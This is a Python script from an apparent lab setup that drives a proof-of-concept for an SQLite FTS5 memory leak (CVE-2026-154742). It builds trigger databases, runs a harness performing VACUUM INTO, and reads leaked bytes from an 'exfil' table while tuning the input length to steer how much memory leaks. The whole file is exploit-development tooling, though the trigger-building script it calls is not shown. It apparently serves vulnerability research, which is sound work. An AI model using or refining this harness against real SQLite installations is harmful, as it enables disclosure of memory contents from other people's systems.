#!/usr/bin/env python3
"""exp_len.py -- length steering of the CVE-2026-154742 leak (lab, SQLite 3.55.0).

For a list of n_x (number of 'x' tokens in the re-inserted text) and n_src (rows in src):
  build the trigger DB (pocs/build_variant.sh), run the harness in `vac log` (READONLY
  open + VACUUM main INTO), then read `exfil` (id, length(block)) and the leaked block.
Prints, per (n_x, n_src): expected nPos = (n_x+3)//2, expected nCopy = varintlen(n_x+3)+nPos,
the block id / length in exfil, and whether the block length equals 281 + expected nCopy
(281 = fixed FTS5 part of the 411-byte block at nCopy=130).
Usage: exp_len.py <harness_dbg|harness_plain> <workdir> [n_x ...]
"""
import os
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
HARNESS = sys.argv[1] if len(sys.argv) > 1 else "/tmp/leak154742-steer/harness_plain"
WORK = sys.argv[2] if len(sys.argv) > 2 else "/tmp/leak154742-steer/steer"
PY = os.environ.get("PY", "/tmp/nb-ios-venv/bin/python")
SQLITE = os.environ.get("SQLITE355", "/tmp/leak154742-steer/sqlite3_cli")
if not os.path.exists(SQLITE):
    SQLITE = "/tmp/fts5-154742/bin/sqlite3_355"
NXS = [int(x) for x in sys.argv[3:]] or [100, 253, 509, 1021, 4093]


def vlen(v):
    if v <= 0x7F:
        return 1
    if v <= 0x3FFF:
        return 2
    if v <= 0x1FFFFF:
        return 3
    return 4


def run(nx, ns=1):
    db = os.path.join(WORK, "v_%d_%d.db" % (nx, ns))
    out = os.path.join(WORK, "v_%d_%d_out.db" % (nx, ns))
    for f in (out, out + "-journal"):
        if os.path.exists(f):
            os.remove(f)
    subprocess.run(["sh", os.path.join(HERE, "pocs", "build_variant.sh"), db, str(nx), str(ns)],
                   check=True, stdout=subprocess.DEVNULL)
    env = dict(os.environ, NB_LOGALL="0")
    r = subprocess.run([HARNESS, "vac", "log", db, out], capture_output=True, text=True, env=env)
    vac = [l for l in r.stdout.splitlines() if l.startswith("VACUUM")]
    rows = ""
    if os.path.exists(out):
        q = subprocess.run([SQLITE, out, "SELECT id||'|'||length(block)||'|'||hex(block) FROM exfil;"],
                           capture_output=True, text=True)
        rows = q.stdout.strip()
    val = nx + 3
    npos = val // 2
    ncopy = vlen(val) + npos
    print("== n_x=%d n_src=%d: value=%d nPos=%d nCopy=%d (expect block %d bytes)"
          % (nx, ns, val, npos, ncopy, 281 + ncopy))
    print("   %s | %s" % (vac[-1] if vac else "(no VACUUM line)", r.stderr.strip()[:120]))
    if not rows:
        print("   exfil: (empty)")
        return None
    for line in rows.splitlines():
        parts = line.split("|")
        bid, blen = parts[0], int(parts[1])
        hx = parts[2] if len(parts) > 2 else ""
        print("   exfil block id=%s len=%d (281+nCopy=%d %s)" % (bid, blen, 281 + ncopy,
              "OK" if blen == 281 + ncopy else "DIFF"))
    return rows


def run_multi(nx, ns):
    """run one (n_x, n_src) case; print the exfil (id,len) histogram."""
    rows = run(nx, ns)
    if rows:
        seen = {}
        for ln in rows.splitlines():
            p = ln.split("|")
            seen.setdefault((p[0], p[1]), 0)
            seen[(p[0], p[1])] += 1
        print("   exfil (id,len)xcount:", seen)
    return rows


if __name__ == "__main__":
    os.makedirs(WORK, exist_ok=True)
    for nx in NXS:
        run(nx)
